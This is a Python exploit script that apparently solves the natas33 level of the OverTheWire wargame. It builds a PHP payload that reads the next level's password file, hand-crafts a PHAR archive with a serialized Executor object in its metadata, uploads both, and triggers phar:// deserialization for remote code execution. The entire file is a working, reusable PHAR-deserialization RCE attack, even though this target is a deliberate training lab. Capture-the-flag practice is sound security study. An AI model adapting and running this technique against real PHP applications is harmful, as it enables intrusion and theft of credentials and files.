#!/usr/bin/env python3
"""natas33 solver: PHAR metadata deserialization RCE.

Given natas33 credentials, recover natas34's password by:
  1. uploading a tiny PHP payload (p.php) that cats the natas34 password,
  2. uploading a hand-built .phar whose serialized metadata is an Executor
     object pointing filename->p.php and signature->md5(p.php), so its
     __destruct passes the md5 check and runs `php p.php`,
  3. requesting md5_file() on a phar:// path, which parses the phar and
     unserializes the metadata; at request shutdown the injected object's
     __destruct fires and executes the payload.

Usage: solve.py natas33 <natas33_password>
"""
import sys, struct, hashlib, binascii, urllib.request

def main():
    user, pw = sys.argv[1], sys.argv[2]
    base = "http://natas33.natas.labs.overthewire.org/index.php"
    auth = "Basic " + __import__("base64").b64encode(f"{user}:{pw}".encode()).decode()

    # --- payload whose output is natas34's password ---
    payload = b"<?php passthru('cat /etc/natas_webpass/natas34'); ?>"
    sig = hashlib.md5(payload).hexdigest()  # derived live, never hardcoded

    # --- serialized Executor with private props mangled as \x00Class\x00prop ---
    meta = (b'O:8:"Executor":3:{'
            b's:18:"\x00Executor\x00filename";s:5:"p.php";'
            b's:19:"\x00Executor\x00signature";s:32:"' + sig.encode() + b'";'
            b's:14:"\x00Executor\x00init";b:0;}')

    # --- build a minimal valid phar (stub, manifest w/ injected metadata, 1 file, SHA1 sig) ---
    stub = b"<?php __HALT_COMPILER(); ?>\r\n"
    fname, fcontent = b"test.txt", b"test"
    crc = binascii.crc32(fcontent) & 0xffffffff
    fe  = struct.pack('<I', len(fname)) + fname
    fe += struct.pack('<I', len(fcontent)) + struct.pack('<I', 0)
    fe += struct.pack('<I', len(fcontent)) + struct.pack('<I', crc)
    fe += struct.pack('<I', 0x1B6) + struct.pack('<I', 0)
    mb  = struct.pack('<I', 1) + b'\x11\x00' + struct.pack('<I', 0x10000)
    mb += struct.pack('<I', 0)                       # empty alias
    mb += struct.pack('<I', len(meta)) + meta + fe
    phar = stub + struct.pack('<I', len(mb)) + mb + fcontent
    phar += hashlib.sha1(phar).digest() + struct.pack('<I', 2) + b'GBMB'

    def upload(filename_field, upfilename, upbytes, uptype="text/plain"):
        boundary = "----natas33boundary"
        body = b""
        for name, val in [("filename", filename_field)]:
            body += (f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{val}\r\n").encode()
        body += (f"--{boundary}\r\nContent-Disposition: form-data; name=\"uploadedfile\"; "
                 f"filename=\"{upfilename}\"\r\nContent-Type: {uptype}\r\n\r\n").encode() + upbytes + b"\r\n"
        body += f"--{boundary}--\r\n".encode()
        req = urllib.request.Request(base, data=body, method="POST")
        req.add_header("Authorization", auth)
        req.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
        return urllib.request.urlopen(req).read().decode(errors="replace")

    upload("p.php", "p.php", payload)                         # 1: stage payload
    upload("test.phar", "test.phar", phar, "application/octet-stream")  # 2: stage phar
    resp = upload("phar://test.phar/test.txt", "x.txt", b"x") # 3: trigger

    import re
    m = re.search(r"firmware update: p\.php\s*<br>\s*([a-zA-Z0-9]{32})", resp)
    if not m:
        m = re.search(r"([a-zA-Z0-9]{32})\s*$", resp.strip())
    if not m:
        sys.exit("FAILED: no password in response:\n" + resp[-400:])
    print(m.group(1))

if __name__ == "__main__":
    main()
